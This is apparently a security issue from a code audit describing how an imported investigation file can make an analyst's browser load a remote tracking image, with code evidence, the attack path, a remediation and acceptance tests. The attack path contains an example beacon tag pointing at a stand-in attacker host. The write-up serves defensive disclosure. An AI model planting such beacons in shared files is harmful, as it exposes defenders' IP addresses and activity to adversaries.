# [Security] Imported investigation can make the browser load a remote image (tracking beacon)

Labels: `security`, `severity:low`  
Finding: SEC-PRIV-001 (docs/security-audit findings.json)

## Problem

OPSEC leak for a security-operations tool: an adversary can confirm that defenders opened a planted case file and learn their egress IP.

## Evidence

`src/features/investigation/repository/investigationZodSchema.ts; src/features/canvas/components/Canvas.tsx; src/features/canvas/nodeTypes/ImageNode.tsx; index.html` lines investigationZodSchema.ts:41; Canvas.tsx:408; ImageNode.tsx:37; index.html (no CSP meta) (investigationSchema node.imageSrc -> toFlowNodes data.src -> ImageNode)

```
investigationZodSchema.ts:41  imageSrc: z.string().optional(),
Canvas.tsx:408               src: n.imageSrc ?? '',
ImageNode.tsx:37             <img src={src} alt={t('nodeVisual.image')} draggable={false} />
index.html: no Content-Security-Policy; GitHub Pages sends none
```

## Attack path

SOURCE: investigation JSON shared with the analyst (email, ticket, chat)
→ TRANSFORMATION: JSON.parse -> investigationSchema accepts any string for imageSrc
→ MISSING CONTROL: no scheme/origin restriction (pasted images are always data: URLs, so remote URLs are never needed) and no CSP img-src
→ SINK: <img src="https://attacker.example/p.gif?case=..."> rendered when the canvas loads
→ IMPACT: attacker learns the analyst's IP, user agent and when the file was opened

## Preconditions

The analyst imports a file prepared by the attacker. No further interaction.

## Remediation

Accept only data:image/(png|jpeg|gif|webp);base64 URLs for imageSrc in the zod schema (matching what paste produces), dropping or blanking anything else on import. Add a CSP meta tag (img-src 'self' data: blob:; default-src 'self') as a second layer.

## Acceptance criteria

Unit test: importing a node with imageSrc 'https://example.com/x.png' is rejected or stripped; a data:image/png;base64 value still loads. Browser check: opening such a file produces no network request to the remote host.
